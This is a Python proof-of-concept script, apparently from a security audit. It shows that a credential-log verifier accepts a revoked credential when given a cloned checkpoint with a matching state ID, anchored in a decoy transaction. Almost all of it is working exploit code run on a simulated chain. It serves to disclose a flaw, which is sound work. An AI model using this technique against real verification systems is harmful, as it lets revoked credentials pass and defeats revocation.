"""PoC-04 (BLOCKER): verify_log_checkpoint same_as_journal_head omits cp_txid == ex_head['checkpoint_txid'] — decoy tx with identical checkpoint_state_id replays stale head, bypassing matured vout 1 spend, UTXO chain, and heartbeat_max_blocks."""
from __future__ import annotations

import copy
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import _helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def main() -> None:
    chain_d = H.make_chain(tip_height=749220)
    issuer = H.register_actor(chain_d, "id/cred-issuer", "ci-owner", {"cred": H.kp("ci-cred")})
    subj_key = H.kp("student-subj")["xonly"]
    log = H.LogBuilder(chain_d, issuer, "cred", label="cred-log")

    # 1. cp_1 issues credential, cp_2 & cp_3 leave credential unrevoked (seq_head = 3 != seq_item + 1)
    cred = H.make_credential(issuer, {"key": subj_key, "mode": "key"}, lifecycle="log_tracked", log_id=log.log_id)
    cred_id = sl.object_id(cred["payload"])
    dk = f"cred:{cred_id}|*"

    cp1, tx1, bp1 = log.append_checkpoint(height=749200, batch_entries=[(0x01, cred)])
    cp2, tx2, _ = log.append_checkpoint(height=749205)
    cp3, tx3, _ = log.append_checkpoint(height=749210)
    cpr_1_in_3 = sl.rfc9162_inclusion_proof(log.ckpt_leaves[:2], 0)

    verifier = H.make_verifier()
    journal = H.make_journal("poc04")

    # Stateful verifier verifies cred against cp_3 -> persists log-head(max_seq=3, tx3)
    res_init = verifier.verify_credential(
        cred, None, sv.ChainView(chain_d), journal=journal, heartbeat_max_blocks=20,
        log_ctx={
            "checkpoint": cp1, "checkpoint_txid": tx1,
            "batch_proof": bp1[sl.log_entry_digest(0x01, sl.content_addr(cred))],
            "head_checkpoint": cp3, "head_checkpoint_txid": tx3,
            "checkpoints_proof": cpr_1_in_3,
            "smt_proof": sl.smt_prove({}, dk),
        },
    )
    assert res_init.verdict == "ADMIT", f"Initial ADMIT failed: {res_init}"

    # 2. Honest operator revokes cred in cp_4 (spending (tx3, 1)), and tip advances far past heartbeat_max_blocks=20!
    rev1 = log.make_revocation(dk, state_seq=1)
    log.denials_kv[dk] = sl.content_addr(rev1)
    cp4, tx4, _ = log.append_checkpoint(height=749230, batch_entries=[(0x02, rev1)])
    H.set_tip(chain_d, 750000)

    # Confirm: presenting real cp_3 (tx3) now properly REFUSES because (tx3, 1) was spent by matured tx4!
    res_real_cp3 = verifier.verify_credential(
        cred, None, sv.ChainView(chain_d), journal=journal, heartbeat_max_blocks=20,
        log_ctx={
            "checkpoint": cp1, "checkpoint_txid": tx1,
            "batch_proof": bp1[sl.log_entry_digest(0x01, sl.content_addr(cred))],
            "head_checkpoint": cp3, "head_checkpoint_txid": tx3,
            "checkpoints_proof": cpr_1_in_3,
            "smt_proof": sl.smt_prove({}, dk),
        },
    )
    print("Replaying real cp_3 after matured cp_4 revocation:", res_real_cp3)
    assert res_real_cp3.verdict == "REFUSE" and res_real_cp3.refusal_code == "CHAIN_FRAME_INVALID"

    # 3. ATTACK: Anchor cp_3_clone (identical payload except prev_log_outpoint = attacker's own UTXO!)
    #    -> checkpoint_state_id(cp_3_clone) == checkpoint_state_id(cp_3)!!
    #    Anchor in decoy tx at fresh height 749999 with unspent vout 1 = cp3.next_log_policy.
    atk_utxo_tx = H.h32("atk-decoy-prev")
    atk_pol = {"kind": "key", "pk": H.kp("atk-decoy-key")["comp"]}
    chain_d["txs"][atk_utxo_tx] = {
        "block_hash": H.add_block(chain_d, 749990),
        "confirmed_height": 749990,
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": H.spk_hex(atk_pol)}},
    }
    cp3_clone_p = copy.deepcopy(cp3["payload"])
    cp3_clone_p["prev_log_outpoint"] = {"txid": atk_utxo_tx, "vout": 0}
    assert sl.checkpoint_state_id(cp3_clone_p) == sl.checkpoint_state_id(cp3["payload"])
    cp3_clone = sl.sign_envelope(cp3_clone_p, [issuer["role_keys"]["cred"]["sk"]])
    decoy_txid = H.h32("decoy-cp3-clone-tx")
    decoy_opret = sl.encode_opreturn(0x14, sl.content_addr(cp3_clone)).hex()
    chain_d["txs"][decoy_txid] = {
        "block_hash": H.add_block(chain_d, 749999),
        "confirmed_height": 749999,
        "inputs": [{"prev_txid": atk_utxo_tx, "prev_vout": 0}],
        "opreturns": [{"script_pubkey_hex": decoy_opret, "value_sat": 0, "vout": 0}],
        "outputs": {
            "0": {"script_pubkey_hex": decoy_opret, "value_sat": 0},
            "1": {"script_pubkey_hex": H.spk_hex(cp3_clone_p["next_log_policy"])},  # UNSPENT!
        },
    }
    chain_d["txs"][atk_utxo_tx]["outputs"]["0"]["spent_by_txid"] = decoy_txid

    # Present cp3_clone to the stateful verifier -> bypasses _verify_0x14_utxo_chain, matured (tx3, 1) spend, AND heartbeat_max_blocks=20!
    res_exploit = verifier.verify_credential(
        cred, None, sv.ChainView(chain_d), journal=journal, heartbeat_max_blocks=20,
        log_ctx={
            "checkpoint": cp1, "checkpoint_txid": tx1,
            "batch_proof": bp1[sl.log_entry_digest(0x01, sl.content_addr(cred))],
            "head_checkpoint": cp3_clone, "head_checkpoint_txid": decoy_txid,
            "checkpoints_proof": cpr_1_in_3,
            "smt_proof": sl.smt_prove({}, dk),
        },
    )
    print("Revoked credential verified with same-state_id decoy cp_3_clone:", res_exploit)
    assert res_exploit.verdict == "ADMIT", f"Expected bypass ADMIT, got {res_exploit}"
    print("POC-04 CONFIRMED: Decoy cp_3_clone with matching checkpoint_state_id replayed revoked credential, bypassing UTXO chain, matured cp_4 spend, AND heartbeat_max_blocks!")


if __name__ == "__main__":
    main()
